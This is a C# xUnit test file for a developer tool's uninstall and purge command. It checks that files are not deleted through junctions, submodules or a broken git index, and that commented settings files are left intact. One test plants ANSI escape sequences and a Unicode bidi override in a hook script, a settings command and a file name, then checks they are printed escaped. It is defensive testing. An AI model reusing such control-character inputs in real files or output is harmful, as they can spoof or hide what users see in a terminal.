        Assert.Equal("db", repository.Read(".tenet/tenet.db"));
        Assert.Equal("line\n", repository.Read(".tenet/logs/tenet-20261126.log"));
        Assert.Equal("gitdir: ../../.git/modules/logs\n", repository.Read(".tenet/logs/.git"));
    }

    // A gitlink committed in another letter case, with no folder on disk at all, still purges nothing.
    [Fact]
    public async Task FR20_PurgeWithAnUpperCaseGitlinkAtLogs_AndNoFolder_DeletesNothing()
    {
        repository.Write("seed.txt", "x\n");
        await repository.GitAsync("add", "seed.txt");
        await repository.GitAsync("commit", "--quiet", "-m", "seed");
        var head = (await repository.GitAsync("rev-parse", "HEAD")).Trim();
        await repository.GitAsync("update-index", "--add", "--cacheinfo", $"160000,{head},.TENET/LOGS");
        repository.Write(".tenet/tenet.db", "db");
        Assert.False(Directory.Exists(repository.PathOf(Path.Combine(".tenet", "logs"))));

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains(".tenet/logs is a git submodule or nested repository", run.Error, StringComparison.Ordinal);
        Assert.Equal("db", repository.Read(".tenet/tenet.db"));
    }

    // SPEC.md §7.14 (T1.16 security review): text read from the repository reaches the terminal escaped. A hook line, a
    // settings command carry a control character and a bidi override, and a purged file name a bidi override (Windows
    // allows no control character in a file name).
    [Fact]
    public async Task FR20_RepositoryTextInTheReport_IsPrintedEscaped()
    {
        repository.Write(".git/hooks/pre-commit", "#!/bin/sh\necho \u001b[2J‮ # tenet\n");
        repository.Write(
            SettingsPath,
            "{\"hooks\": {\"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop \\u001b[31m\u202e\", \"timeout\": 2}]}]}}\n");
        repository.Write(".tenet/tenet.db‮", "x");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.DoesNotContain('\u001b', run.Output + run.Error);
        Assert.DoesNotContain('‮', run.Output + run.Error);
        Assert.Contains("echo \\x1B[2J\\u{202E} # tenet", run.Error, StringComparison.Ordinal);
        Assert.Contains("tenet hook claude-code stop \\x1B[31m\\u{202E}", run.Error, StringComparison.Ordinal);
        Assert.Contains("Deleted .tenet/tenet.db\\u{202E}.", run.Output, StringComparison.Ordinal);
    }

    // Fail closed: when git cannot answer (here a broken index), purge deletes nothing.
    [Fact]
    public async Task FR20_PurgeWhenGitCannotCheck_DeletesNothing()
    {
        repository.Write(".tenet/tenet.db", "db");
        repository.Write(".tenet/logs/tenet-20261126.log", "line\n");
        repository.Write(".git/index", "not an index");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("db", repository.Read(".tenet/tenet.db"));
        Assert.Equal("line\n", repository.Read(".tenet/logs/tenet-20261126.log"));
    }

    // A comment inside Tenet's own group is the developer's: the file is left alone and reported (T1.17-c), and the
    // refusal is the only thing said about the file init created.
    [Theory]
    [InlineData("\"type\": \"command\",", " /* mine */")]
    [InlineData("\"matcher\": \"Edit|Write\",", " // mine\n")]
    public async Task FR20_CommentInsideTenetsGroup_TheFileIsLeftAlone(string after, string comment)
    {
        await InitRun.RunAsync(repository);
        var settings = repository.Read(SettingsPath);
        var at = settings.IndexOf(after, StringComparison.Ordinal);
        Assert.True(at >= 0, settings);
        var commented = settings.Insert(at + after.Length, comment);
        repository.Write(SettingsPath, commented);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("a comment inside", run.Error, StringComparison.Ordinal);
        Assert.Equal(commented, repository.Read(SettingsPath));
        Assert.DoesNotContain("other content now", run.Output, StringComparison.Ordinal);
    }

    // A refused settings file is reported once, with the reason; not also as "kept, it has other content now".
    [Fact]
    public async Task FR20_RefusedSettingsFileInitCreated_IsReportedOnlyWithTheReason()
    {
        await InitRun.RunAsync(repository);
        repository.Write(SettingsPath, "{ not json");

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("not valid JSON", run.Error, StringComparison.Ordinal);
        Assert.DoesNotContain("other content now", run.Output, StringComparison.Ordinal);
        Assert.Equal("{ not json", repository.Read(SettingsPath));
    }

    // A comment inside an event list or hooks object init created would go with it when it is removed whole: the file is
    // left byte for byte and reported, and neither it nor the .claude folder is deleted.
    [Theory]
    [InlineData("\"Stop\"", '[', " /* my note */")]
    [InlineData("\"Stop\"", ':', " /* my note */")]
    [InlineData("\"hooks\"", '{', " // note\n")]
    public async Task FR20_CommentInABlockInitCreated_TheFileIsLeftAlone(string name, char after, string comment)
    {
        await InitRun.RunAsync(repository);
        var settings = repository.Read(SettingsPath);
        var at = settings.IndexOf(after, settings.IndexOf(name, StringComparison.Ordinal));
        var commented = settings.Insert(at + 1, comment);
        repository.Write(SettingsPath, commented);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("did not change the file", run.Error, StringComparison.Ordinal);
        Assert.Equal(commented, repository.Read(SettingsPath));
        Assert.DoesNotContain($"Deleted {SettingsPath}", run.Output, StringComparison.Ordinal);
        Assert.True(Directory.Exists(repository.PathOf(".claude")));
    }

    // Only a list flag is set (the hooks object and the Stop list were the developer's): the list with a comment stays too.
    [Fact]
    public async Task FR20_CommentInAListInitCreatedNextToTheDevelopersEvents_TheFileIsLeftAlone()
    {
        repository.Write(SettingsPath, "{\n  \"hooks\": {\n    \"Stop\": [\n      {\"hooks\": [{\"type\": \"command\", \"command\": \"say a\"}]}\n    ]\n  }\n}\n");
        await InitRun.RunAsync(repository);
        var settings = repository.Read(SettingsPath);
        var at = settings.IndexOf('[', settings.IndexOf("\"SessionStart\"", StringComparison.Ordinal));
        var commented = settings.Insert(at + 1, " // keep\n");
        repository.Write(SettingsPath, commented);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal(commented, repository.Read(SettingsPath));
    }

    // git's index may spell Tenet's files in other upper and lower case (a case-insensitive checkout): they count as
    // tracked and are kept, and the hint names the spelling git has, which `git rm --cached` needs.
    [Fact]
    public async Task FR20_PurgeWithCaseVariantTrackedFiles_KeepsThem()
    {
        repository.Write(".tenet/tenet.db", "db");
        repository.Write(".tenet/logs/tenet-1.log", "line\n");
        var blob = (await repository.GitAsync("hash-object", "-w", repository.PathOf(".tenet/tenet.db"))).Trim();
        await repository.GitAsync("update-index", "--add", "--cacheinfo", $"100644,{blob},.TENET/Tenet.DB");
        await repository.GitAsync("update-index", "--add", "--cacheinfo", $"100644,{blob},.TENET/LOGS/Tenet-1.LOG");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("db", repository.Read(".tenet/tenet.db"));
        Assert.Equal("line\n", repository.Read(".tenet/logs/tenet-1.log"));
        Assert.Contains("git rm --cached -- .TENET/Tenet.DB`", run.Error, StringComparison.Ordinal);
        Assert.Contains("git rm --cached -- .TENET/LOGS/Tenet-1.LOG`", run.Error, StringComparison.Ordinal);
    }

    // A junction (Windows; a directory link elsewhere) at .tenet/logs that points outside the repository: nothing is
    // deleted through it, and Tenet's database beside it is not deleted either.
    [Fact]
    public async Task FR20_LogsFolderIsAJunctionOutsideTheRepository_NothingIsDeleted()
    {
        var outside = Directory.CreateDirectory(Path.Combine(repository.Outside, "outside-logs")).FullName;
        File.WriteAllText(Path.Combine(outside, "tenet-20261126.log"), "outside log\n");
        File.WriteAllText(Path.Combine(outside, "other.txt"), "other\n");
        repository.Write(".tenet/tenet.db", "db");
        TestLinks.Directory(repository.PathOf(Path.Combine(".tenet", "logs")), outside);

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("outside log\n", File.ReadAllText(Path.Combine(outside, "tenet-20261126.log")));
        Assert.Equal("other\n", File.ReadAllText(Path.Combine(outside, "other.txt")));
        Assert.Equal("db", repository.Read(".tenet/tenet.db"));
        Assert.NotNull(new DirectoryInfo(repository.PathOf(Path.Combine(".tenet", "logs"))).LinkTarget);
    }

    // DECISIONS P3-10 (b): uninstall, like init, refuses a file in which a marker starts more than one line, or that
    // has a bare carriage return, behind which a block would be missed (T3.10 review).
    [Theory]
    [InlineData("<!-- tenet:begin (generated; do not edit by hand) -->\na\n<!-- tenet:end -->\n<!-- tenet:begin (generated; do not edit by hand) -->\nb\n<!-- tenet:end -->\n")]
    [InlineData("<!-- tenet:begin (generated; do not edit by hand) -->\n<!-- tenet:begin (generated; do not edit by hand) -->\na\n<!-- tenet:end -->\n")]
    [InlineData("top\r<!-- tenet:begin (generated; do not edit by hand) -->\rold\r<!-- tenet:end -->\r")]
    public async Task FR20_AgentsFileWithARepeatedMarkerOrABareCarriageReturn_IsLeftAloneAndReported(string broken)
    {
        repository.Write("AGENTS.md", broken);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("by hand", run.Error, StringComparison.Ordinal);
        Assert.Equal(broken, repository.Read("AGENTS.md"));
    }
}
